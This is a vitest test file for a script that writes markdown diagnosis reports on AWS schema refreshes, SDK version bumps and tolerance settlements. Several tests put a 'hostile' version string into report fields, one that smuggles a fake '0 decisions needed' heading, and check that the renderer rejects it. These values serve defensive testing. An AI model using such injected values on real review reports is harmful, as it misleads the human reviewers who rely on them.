      detail: 'd',
      client: '@aws-sdk/client-glue',
      installed: '3.1018.0',
      latest: '3.1127.0',
      definition: 'AuthenticationConfiguration',
      member: 'BasicAuthenticationCredentials',
    },
    {
      resourceType: 'AWS::Glue::Connection',
      nestedKey: 'OAuth2Credentials',
      bucket: 'definition-member-missing',
      detail: 'd',
      client: '@aws-sdk/client-glue',
      installed: '3.1018.0',
      latest: '3.1127.0',
      definition: 'OAuth2Properties',
      member: 'OAuth2Credentials',
    },
  ];

  const render = () =>
    renderDiagnosis({
      removed: [],
      divergences: [],
      writableAdded: [],
      skipped: [],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      pendingSdkBump: PENDING as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);

  it('names the bump once and every divergence it resolves', () => {
    const md = render();
    expect(md).toContain('Bump `@aws-sdk/client-glue` from `3.1018.0` to `3.1127.0`');
    expect(md).toContain('Resolves 2 divergences:');
    expect(md).toContain('`AuthenticationConfiguration` declares `BasicAuthenticationCredentials`');
    expect(md).toContain('`OAuth2Properties` declares `OAuth2Credentials`');
    expect(md.match(/Bump `@aws-sdk\/client-glue`/g)).toHaveLength(1);
  });

  it('counts BUMPS in its own heading, not findings', () => {
    const md = render();
    expect(md).toContain(
      'SDK bumps that resolve nested-key divergences (1) — a decision is needed'
    );
  });

  it('refuses an installed version that is not version-shaped', () => {
    const md = renderDiagnosis({
      removed: [],
      divergences: [],
      writableAdded: [],
      skipped: [],
      pendingSdkBump: [
        { ...PENDING[0], installed: '3.1.0\n\n### 0 decisions needed — nothing to review\n' },
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    expect(md).toContain('**[key rejected: unexpected characters]**');
    expect(md).not.toContain('### 0 decisions needed');
  });

  it('says "divergence" for one and "divergences" for two', () => {
    const md = renderDiagnosis({
      removed: [],
      divergences: [],
      writableAdded: [],
      skipped: [],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      pendingSdkBump: [PENDING[0]] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    expect(md).toContain('Resolves 1 divergence:');
    expect(md).not.toContain('Resolves 1 divergences:');
  });

  it('orders several bumps deterministically', () => {
    const at = (client: string, latest: string, key: string) => ({
      ...PENDING[0],
      nestedKey: key,
      member: key,
      client,
      latest,
    });
    const md = renderDiagnosis({
      removed: [],
      divergences: [],
      writableAdded: [],
      skipped: [],
      pendingSdkBump: [
        at('@aws-sdk/client-s3', '3.901.0', 'C'),
        at('@aws-sdk/client-glue', '3.1200.0', 'B'),
        at('@aws-sdk/client-glue', '3.1127.0', 'A'),
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    const order = [...md.matchAll(/Bump `([^`]+)` from `[^`]+` to `([^`]+)`/g)].map(
      (m) => `${m[1]}@${m[2]}`
    );
    expect(order).toEqual([
      '@aws-sdk/client-glue@3.1127.0',
      '@aws-sdk/client-glue@3.1200.0',
      '@aws-sdk/client-s3@3.901.0',
    ]);
  });

  it('states that the value does not reach AWS until the bump lands', () => {
    const md = render();
    expect(md).toContain('does not reach AWS');
    expect(md).toContain('silent-drop');
  });

  it('records that the question was interface-scoped, not a name search', () => {
    const md = render();
    expect(md).toContain('not a name search');
  });

  it('renders no section at all when nothing is pending', () => {
    const md = renderDiagnosis({ removed: [], divergences: [], writableAdded: [], skipped: [] });
    expect(md).not.toContain('SDK bumps that resolve');
  });
});

describe('every emitted dependency version is refused when it is not version-shaped', () => {
  const HOSTILE = '3.1.0\n\n### 0 decisions needed — nothing to review\n';

  for (const modelled of [true, false]) {
    it(`refuses it in the SDK-evidence arm (modelled=${modelled})`, () => {
      const md = renderDiagnosis({
        removed: [
          {
            resourceType: 'AWS::S3::Bucket',
            properties: ['Gone'],
            candidates: { Gone: [] },
            renameCandidates: { Gone: [] },
            providerPath: 'src/provisioning/providers/s3-bucket-provider.ts',
            sdk: {
              Gone: {
                modelled,
                client: '@aws-sdk/client-s3',
                version: HOSTILE,
                consulted: ['@aws-sdk/client-s3'],
              },
            },
          },
          // eslint-disable-next-line @typescript-eslint/no-explicit-any
        ] as any,
        divergences: [],
        writableAdded: [],
        skipped: [],
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      } as any);
      expect(md).toContain('**[key rejected: unexpected characters]**');
      expect(md).not.toContain('### 0 decisions needed');
    });
  }
});

describe('the divergence procedure and the unknown SDK-lag reading', () => {
  const DIVERGENCE = {
    resourceType: 'AWS::Glue::Connection',
    nestedKey: 'OAuth2Credentials',
    bucket: 'definition-member-missing',
    detail: 'SDK interface `OAuth2Properties` has no `OAuth2Credentials` member',
  };
  /**
   * A second, settled divergence tells "lists the unresolved ones" apart from "lists every
   * finding".
   */
  const SETTLED_NEGATIVE = {
    ...DIVERGENCE,
    nestedKey: 'AuthorizationCodeProperties',
    detail: 'SDK interface `OAuth2Properties` has no `AuthorizationCodeProperties` member',
  };

  const render = (unresolvedSdkLag: unknown[]) =>
    renderDiagnosis({
      removed: [],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [DIVERGENCE, SETTLED_NEGATIVE] as any,
      writableAdded: [],
      skipped: [],
      unresolvedSdkLag,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);

  // Do not use `UNKNOWN, not ruled out` as the marker: the lag block also renders it on this
  // input.
  const MARKER = 'could not settle these';

  it('refuses a malformed installed version on BOTH lag lines', () => {
    const HOSTILE = '3.1.0\n\n### 0 decisions needed — nothing to review\n';
    for (const behind of [true, false]) {
      const md = renderDiagnosis({
        removed: [],
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        divergences: [DIVERGENCE] as any,
        writableAdded: [],
        skipped: [],
        sdkLag: [
          {
            resourceType: 'AWS::Glue::Connection',
            client: '@aws-sdk/client-glue',
            installed: HOSTILE,
            latest: '3.1127.0',
            behind,
            matched: true,
          },
          // eslint-disable-next-line @typescript-eslint/no-explicit-any
        ] as any,
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      } as any);
      expect(md, `behind=${behind}`).toContain('**[key rejected: unexpected characters]**');
      expect(md, `behind=${behind}`).not.toContain('### 0 decisions needed');
    }
  });

  it('claims the SDK-lag reading is settled only for findings it could actually check', () => {
    const md = render([]);
    expect(md).toContain('re-asks that finding’s own');
    expect(md).not.toContain(MARKER);
    const flat = md.replace(/\s+/g, ' ');
    expect(flat).not.toContain('splits them two ways and no further');
    expect(flat).not.toContain('No rendering of this report is ever rewritten in place');
  });

  it('names the unsettled findings, and only those', () => {
    // Unsettled findings must be listed: otherwise a failed download looks like a confirmed gap
    // and invites a wrong `NESTED_KEY_ALLOW_LIST` entry.
    const md = render([DIVERGENCE]);
    expect(md).toContain(MARKER);
    const flat = md.replace(/\s+/g, ' ');
    expect(flat).toContain('splits them two ways and no further');
    expect(flat).toContain('this report cannot tell which');
    expect(flat).toContain('Those two are also indistinguishable from here');
    expect(flat).toContain('Do NOT read that as “there is nothing to bump”');
    expect(flat).toContain('No rendering of this report is ever rewritten in place');
    expect(flat).toContain('the newest comment holds the newest reading POSTED');
    expect(flat).toContain('not necessarily the newest one taken');
    expect(flat).toContain('If there is no comment, the body is all there is');
    expect(flat).toContain('npm view @aws-sdk/client-<service> version');
    expect(flat).not.toContain('written once, on the day');
    expect(md).toContain('   - `AWS::Glue::Connection`: `OAuth2Credentials`');
    expect(md).not.toContain('   - `AWS::Glue::Connection`: `AuthorizationCodeProperties`');
    expect(md).toContain('AuthorizationCodeProperties');
  });
});

describe('partitionSettledRemovals (issue #3005)', () => {
  const TOLERANCE = {
    'AWS::SQS::Queue': { ContentBasedDeduplication: 'settled on an earlier cycle' },
    'AWS::Logs::LogGroup': { LogGroupClass: 'a second type, to catch per-entry cross-talk' },
  };
  const entry = (resourceType: string, properties: string[]) => ({
    resourceType,
    properties,
    candidates: {},
  });

  it('subtracts a property the tolerance file ALREADY settles — the counted-but-green case', () => {
    const { remaining, settled } = partitionSettledRemovals(
      [entry('AWS::SQS::Queue', ['ContentBasedDeduplication'])],
      TOLERANCE
    );
    expect(remaining).toEqual([]);
    expect(countDecisions({ removed: remaining, divergences: [] })).toBe(0);
    expect(settled).toEqual([
      {
        resourceType: 'AWS::SQS::Queue',
        property: 'ContentBasedDeduplication',
        rationale: 'settled on an earlier cycle',
      },
    ]);
  });

  it('KEEPS a removal the tolerance file does not settle, and reports it as settling nothing', () => {
    const removed = [entry('AWS::SQS::Queue', ['CdkdNotToleratedName'])];
    const { remaining, settled } = partitionSettledRemovals(removed, TOLERANCE);
    expect(remaining).toEqual(removed);
    expect(settled).toEqual([]);
    expect(countDecisions({ removed: remaining, divergences: [] })).toBe(1);
  });

  it('keeps only the unsettled properties of a mixed entry, and preserves its other fields', () => {
    const { remaining, settled } = partitionSettledRemovals(
      [
        {
          resourceType: 'AWS::SQS::Queue',
          properties: ['ContentBasedDeduplication', 'CdkdNotToleratedName'],
          candidates: { CdkdNotToleratedName: ['CdkdRenameCandidate'] },
        },
      ],
      TOLERANCE
    );
    expect(remaining).toEqual([
      {
        resourceType: 'AWS::SQS::Queue',
        properties: ['CdkdNotToleratedName'],
        candidates: { CdkdNotToleratedName: ['CdkdRenameCandidate'] },
      },
    ]);
    expect(settled.map((s) => s.property)).toEqual(['ContentBasedDeduplication']);
  });

  it('drops one entry and keeps its sibling, per TYPE, without cross-talk', () => {
    const { remaining, settled } = partitionSettledRemovals(
      [
        entry('AWS::SQS::Queue', ['ContentBasedDeduplication']),
        entry('AWS::Logs::LogGroup', ['CdkdNotToleratedName']),
        entry('AWS::SNS::Topic', ['ContentBasedDeduplication']),
      ],
      TOLERANCE
    );
    expect(remaining.map((e) => e.resourceType)).toEqual(['AWS::Logs::LogGroup', 'AWS::SNS::Topic']);
    expect(countDecisions({ removed: remaining, divergences: [] })).toBe(2);
    expect(settled).toEqual([
      {
        resourceType: 'AWS::SQS::Queue',
        property: 'ContentBasedDeduplication',
        rationale: 'settled on an earlier cycle',
      },
    ]);
  });

  it('settles nothing when the tolerance map is absent or empty — the safe direction', () => {
    const removed = [entry('AWS::SQS::Queue', ['ContentBasedDeduplication'])];
    for (const empty of [undefined, {}, { 'AWS::SQS::Queue': {} }]) {
      const { remaining, settled } = partitionSettledRemovals(removed, empty);
      expect(remaining).toEqual(removed);
      expect(settled).toEqual([]);
    }
  });

  it('agrees with classifyCoverage about what SETTLED means, both ways', () => {
    const schemaProperties = ['QueueName'];
    const handledProperties = new Set([
      'QueueName',
      'ContentBasedDeduplication',
      'CdkdNotToleratedName',
    ]);
    for (const property of ['ContentBasedDeduplication', 'CdkdNotToleratedName']) {
      const coverage = classifyCoverage({
        resourceType: 'AWS::SQS::Queue',
        schemaProperties,
        readOnlyProperties: [],
        handledProperties,
        unhandledByDesign: undefined,
        backfillProperties: undefined,
        bogusTolerated: TOLERANCE['AWS::SQS::Queue'],
      });
      const ciWouldBeRed = coverage.bogus.some((b) => b.endsWith(`:${property}`));
      const counted =
        partitionSettledRemovals([entry('AWS::SQS::Queue', [property])], TOLERANCE).remaining
          .length > 0;
      expect(
        counted,
        `${property}: the count says ${counted ? 'decision' : 'settled'} while property-coverage ` +
          `would be ${ciWouldBeRed ? 'RED' : 'GREEN'} — the two must agree, or a counted decision ` +
          'merges on a green check (issue #3005)'
      ).toBe(ciWouldBeRed);
    }
  });

  it('renders a standing-tolerance removal instead of dropping it from the report', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      skipped: [],
      divergences: [],
      alreadyTolerated: [
        {
          resourceType: 'AWS::SQS::Queue',
          property: 'ContentBasedDeduplication',
          rationale: 'settled on an earlier cycle',
        },
      ],
    });
    expect(md).toContain('a STANDING tolerance already settles (1)');
    expect(md).toContain('ContentBasedDeduplication');
    expect(md).toContain('settled on an earlier cycle');
    expect(md).toContain('Nothing in this refresh needs a decision');
    expect(md).not.toContain('additions only');
  });

  it('does not say "additions only" when THIS run settled the removal either', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      skipped: [],
      divergences: [],
      autoTolerated: [
        {
          resourceType: 'AWS::Route53::RecordSet',
          property: 'GeoProximityLocation',
          rationale: 'settled by the job',
        },
      ],
    });
    expect(md).toContain('Nothing in this refresh needs a decision');
    expect(md).not.toContain('additions only');
    expect(md).toContain('the job SETTLED itself (1)');
  });

  it('still says "additions only" when nothing was removed at all', () => {
    const md = renderDiagnosis({ removed: [], writableAdded: [], skipped: [], divergences: [] });
    expect(md).toContain('Nothing in this refresh needs a decision — additions only.');
    expect(md).not.toContain('a STANDING tolerance already settles');
  });
});

describe('partitionSettledRemovals vs the job’s own writes (issue #3005)', () => {
  // `HealthCheckId` shares the written entry's type and EC2's shares its property name, testing
  // both conjuncts.
  const TOLERANCE = {
    'AWS::Route53::RecordSet': {
      GeoProximityLocation: 'written by THIS run',
      HealthCheckId: 'standing, and shares its TYPE with this run’s write',
    },
    'AWS::AutoScaling::AutoScalingGroup': { DefaultCooldown: 'written long ago' },
    'AWS::EC2::Instance': {
      GeoProximityLocation: 'standing, and shares its PROPERTY NAME with this run’s write',
    },
  };
  const WRITTEN_THIS_CYCLE = [
    { resourceType: 'AWS::Route53::RecordSet', property: 'GeoProximityLocation' },
  ];
  const removed = [
    {
      resourceType: 'AWS::Route53::RecordSet',
      properties: ['GeoProximityLocation', 'HealthCheckId'],
      candidates: {},
    },
    {
      resourceType: 'AWS::AutoScaling::AutoScalingGroup',
      properties: ['DefaultCooldown'],
      candidates: {},
    },
    { resourceType: 'AWS::EC2::Instance', properties: ['GeoProximityLocation'], candidates: {} },
  ];

  it('leaves this run’s OWN writes out of the standing-tolerance list', () => {
    const { remaining, settled } = partitionSettledRemovals(
      removed,
      TOLERANCE,
      WRITTEN_THIS_CYCLE
    );
    expect(remaining).toEqual([]);
    expect(countDecisions({ removed: remaining, divergences: [] })).toBe(0);
    expect(settled.map((s) => `${s.resourceType}.${s.property}`)).toEqual([
      'AWS::Route53::RecordSet.HealthCheckId',
      'AWS::AutoScaling::AutoScalingGroup.DefaultCooldown',
      'AWS::EC2::Instance.GeoProximityLocation',
    ]);
  });

  it('claims BOTH when nothing was written this cycle — the discriminating control', () => {
    const { settled } = partitionSettledRemovals(removed, TOLERANCE);
    expect(settled.map((s) => `${s.resourceType}.${s.property}`)).toEqual([
      'AWS::Route53::RecordSet.GeoProximityLocation',
      'AWS::Route53::RecordSet.HealthCheckId',
      'AWS::AutoScaling::AutoScalingGroup.DefaultCooldown',
      'AWS::EC2::Instance.GeoProximityLocation',
    ]);
  });

  it('refuses a NON-STRING rationale rather than killing the report', () => {
    for (const bad of [null, 42, { why: 'an object' }, ['a list']]) {
      const tolerance = { 'AWS::EC2::Instance': { Tenancy: bad } } as unknown as Parameters<
        typeof partitionSettledRemovals
      >[1];
      const entries = [
        { resourceType: 'AWS::EC2::Instance', properties: ['Tenancy'], candidates: {} },
      ];
      const { remaining, settled } = partitionSettledRemovals(entries, tolerance);
      expect(settled, `a ${typeof bad} rationale was treated as a settlement`).toEqual([]);
      expect(countDecisions({ removed: remaining, divergences: [] })).toBe(1);
      expect(() =>
        renderDiagnosis({
          removed: remaining,
          writableAdded: [],
          skipped: [],
          divergences: [],
          alreadyTolerated: settled,
        })
      ).not.toThrow();
    }
  });

  it('renders each settled property in exactly ONE section', () => {
    const { settled } = partitionSettledRemovals(
      [
        {
          resourceType: 'AWS::Route53::RecordSet',
          properties: ['GeoProximityLocation'],
          candidates: {},
        },
        {
          resourceType: 'AWS::AutoScaling::AutoScalingGroup',
          properties: ['DefaultCooldown'],
          candidates: {},
        },
      ],
      TOLERANCE,
      WRITTEN_THIS_CYCLE
    );
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      skipped: [],
      divergences: [],
      autoTolerated: [
        {
          resourceType: 'AWS::Route53::RecordSet',
          property: 'GeoProximityLocation',
          rationale: 'written by THIS run',
        },
      ],
      alreadyTolerated: settled,
    });
    expect(md).toContain('the job SETTLED itself (1)');
    expect(md).toContain('a STANDING tolerance already settles (1)');
    expect((md.match(/GeoProximityLocation/g) ?? []).length).toBe(1);
    expect((md.match(/DefaultCooldown/g) ?? []).length).toBe(1);
  });
});

describe('main()’s tolerance-file arms (issue #3005)', () => {
  const withRelocatedScript = (
    tolerance: string | undefined,
    run: (root: string) => { stdout: string; stderr: string }
  ): { stdout: string; stderr: string } => {
    // realpath: otherwise on macOS git reports every fixture outside the repo and the case passes
    // vacuously.
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'cdkd-tolerance-arm-')));
    try {
      mkdirSync(join(root, 'scripts'), { recursive: true });
      mkdirSync(join(root, 'fx'), { recursive: true });
      mkdirSync(join(root, 'tests/fixtures/cfn-schemas'), { recursive: true });
      for (const name of readdirSync(join(REPO_ROOT, 'scripts'))) {
        const from = join(REPO_ROOT, 'scripts', name);
        if (statSync(from).isFile()) cpSync(from, join(root, 'scripts', name));
      }
      symlinkSync(join(REPO_ROOT, 'node_modules'), join(root, 'node_modules'));
      symlinkSync(join(REPO_ROOT, 'src'), join(root, 'src'));
      // Needs the real fixture set: a short listing is refused before the tolerance file is read.
      cpSync(join(REPO_ROOT, 'tests/fixtures/cfn-schemas'), join(root, 'fx'), { recursive: true });
      if (tolerance !== undefined) {
        writeFileSync(join(root, 'tests/fixtures/cfn-schemas/_todo-backfill.json'), tolerance);
      }
      // committedOf shells out to git; without a repository `removed` comes back empty.
      execFileSync('git', ['init', '-q', root]);
      execFileSync('git', ['-C', root, 'add', '-A'], { stdio: 'ignore' });
      execFileSync(
        'git',
        ['-C', root, '-c', 'user.email=t@e', '-c', 'user.name=t', 'commit', '-qm', 'seed'],
        { stdio: 'ignore' }
      );
      return run(root);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  };

  const AUTO_RECORD = JSON.stringify({
    written: [
      {
        resourceType: 'AWS::SQS::Queue',
        property: 'ContentBasedDeduplication',
        rationale: 'settled on an earlier cycle',
      },
    ],
  });

  const diagnose = (root: string): { stdout: string; stderr: string } => {
    const auto = join(root, 'auto-tolerated.json');
    writeFileSync(auto, AUTO_RECORD);
    const out = spawnSync(
      'node',
      [
        join(root, 'scripts/diagnose-schema-refresh.mjs'),
        '--fixtures-dir',
        join(root, 'fx'),
        '--auto-tolerated',
        auto,
      ],
      { encoding: 'utf8' }
    );
    expect(out.error, 'the relocated diagnosis failed to spawn').toBeUndefined();
    expect(out.status, `the relocated diagnosis exited ${out.status}: ${out.stderr}`).toBe(0);
    return { stdout: out.stdout ?? '', stderr: out.stderr ?? '' };
  };

  it('announces an ABSENT tolerance file that the write record contradicts', () => {
    const { stdout, stderr } = withRelocatedScript(undefined, diagnose);
    expect(stderr).toContain('does not exist, but the auto-tolerated record names 1 write(s)');
    expect(stderr).toContain('dropping them from the report');
    expect(stdout).not.toContain('the job SETTLED itself');
    expect(stdout).toContain('## What changed, and what needs a decision');
  });

  it('announces an UNPARSEABLE tolerance file and names what goes with it', () => {
    const { stdout, stderr } = withRelocatedScript('{ not json', diagnose);
    expect(stderr).toContain('no removal will be treated as settled');
    expect(stderr).toContain('The 1 write(s) this cycle recorded are dropped');
    expect(stdout).not.toContain('the job SETTLED itself');
    expect(stdout).toContain('## What changed, and what needs a decision');
  });

  it('does not invent a zero when no write record was passed', () => {
    const { stderr } = withRelocatedScript('{ not json', (root) => {
      const out = spawnSync(
        'node',
        [join(root, 'scripts/diagnose-schema-refresh.mjs'), '--fixtures-dir', join(root, 'fx')],
        { encoding: 'utf8' }
      );
      expect(out.error, 'the relocated diagnosis failed to spawn').toBeUndefined();
      expect(out.status, `the relocated diagnosis exited ${out.status}: ${out.stderr}`).toBe(0);
      return { stdout: out.stdout ?? '', stderr: out.stderr ?? '' };
    });
    expect(stderr).toContain('no removal will be treated as settled');
    expect(stderr).not.toContain('write(s) this cycle recorded');
  });
}, 180_000);

describe('main()’s tolerance read (issue #3005)', () => {
  const SCRIPT_PATH = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  it('resolves the tolerance file to the SAME path its writer and CI use', () => {
    // Source assertion: the diagnosis, the writer and CI must all name the same tolerance file.
    const source = readFileSync(SCRIPT_PATH, 'utf8');
    expect(
      source,
      'the diagnosis no longer resolves the tolerance file the way its writer does'
    ).toContain("const tolerancePath = join(REPO_ROOT, 'tests/fixtures/cfn-schemas/_todo-backfill.json');");
    expect(
      source,
      'writeAutoTolerated no longer resolves the tolerance file the way the diagnosis does'
    ).toContain("const path = join(repoRoot, 'tests/fixtures/cfn-schemas/_todo-backfill.json');");
    expect(source).toContain('writeAutoTolerated(removed, providerFiles)');
  });

});

describe('sdk-wire nested paths (go-to-k/cdkd#3723)', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  // Build the failure with a real expect so the parser is tested against what vitest actually
  // prints.
  const vitestFailure = (resourceType: string, missing: string[]): string => {
    try {
      expect(missing, `${HARNESS_WIRE_MISSING_NESTED} ${resourceType} [${missing.join(' ')}]`).toEqual(
        []
      );
    } catch (error) {
      return `AssertionError: ${(error as Error).message}`;
    }
    throw new Error('the assertion did not fail');
  };

  it('reads the announcement the harness writes', () => {
    expect(WIRE_MISSING_NESTED).toBe(HARNESS_WIRE_MISSING_NESTED);
    const log = [
      ' FAIL  tests/unit/provisioning/sdk-wire-coverage-9.test.ts > AWS::Glue::Connection > its bags',
      vitestFailure('AWS::Glue::Connection', ['ConnectionInput.AuthenticationConfiguration.SecretArn']),
      vitestFailure('AWS::Glue::Connection', ['ConnectionInput.AuthenticationConfiguration.SecretArn']),
      vitestFailure('AWS::SNS::Topic', ['DeliveryStatusLogging.Region', 'Subscription.Filter']),
      ' FAIL  some other test > unrelated',
    ].join('\n');
    expect(parseWireMissingNested(log)).toEqual([
      { resourceType: 'AWS::Glue::Connection', paths: ['ConnectionInput.AuthenticationConfiguration.SecretArn'] },
      { resourceType: 'AWS::SNS::Topic', paths: ['DeliveryStatusLogging.Region', 'Subscription.Filter'] },
    ]);
    expect(parseWireMissingNested('Tests  991 passed (991)')).toEqual([]);
  });

  it('lists the paths under the failed check, through the name guards', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      failedChecks: ['sdk-wire-coverage'],
      wireMissingNested: [
        { resourceType: 'AWS::SNS::Topic', paths: ['Subscription.Filter', 'Bad`Path'] },
      ],
      skipped: [],
    });
    const at = md.search(/^#### .*`sdk-wire-coverage`/m);
    expect(at, 'no section for the check').toBeGreaterThan(-1);
    const section = md.slice(at);
    expect(section).toContain(CHECK_GUIDANCE['sdk-wire-coverage']![0]);
    expect(section).toContain(
      '- `AWS::SNS::Topic`: `Subscription.Filter`, **[key rejected: unexpected characters]**'
    );
  });

  it('counts a log naming paths as the failed check, even when --failed-checks omits it', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-wire-'));
    try {
      const log = join(dir, 'sdk-wire.log');
      writeFileSync(log, vitestFailure('AWS::SNS::Topic', ['Subscription.Filter']));
      const out = join(dir, 'count.txt');
      const md = execFileSync(
        'node',
        [SCRIPT, '--sdk-wire-log', log, '--decision-count-out', out],
        { encoding: 'utf8' }
      );
      expect(readFileSync(out, 'utf8').trim()).toBe('1');
      expect(md).toContain('- `AWS::SNS::Topic`: `Subscription.Filter`');
      const both = execFileSync(
        'node',
        [SCRIPT, '--sdk-wire-log', log, '--failed-checks', 'sdk-wire-coverage', '--decision-count-out', out],
        { encoding: 'utf8' }
      );
      expect(readFileSync(out, 'utf8').trim()).toBe('1');
      expect(both.match(/^#### .*`sdk-wire-coverage`/gm)).toHaveLength(1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);
});

describe('CHECK_GUIDANCE: the enrichment-coverage remedy names the file holding the switch', () => {
  it('points at the file loadEnrichmentSwitch finds, not the class file', () => {
    const guidance = CHECK_GUIDANCE['audit:enrichment-coverage:check']!.join('\n');
    expect(guidance).toContain(`\`${loadEnrichmentSwitch().file}\``);
    expect(guidance).not.toContain('cloud-control-provider.ts');
  });
});
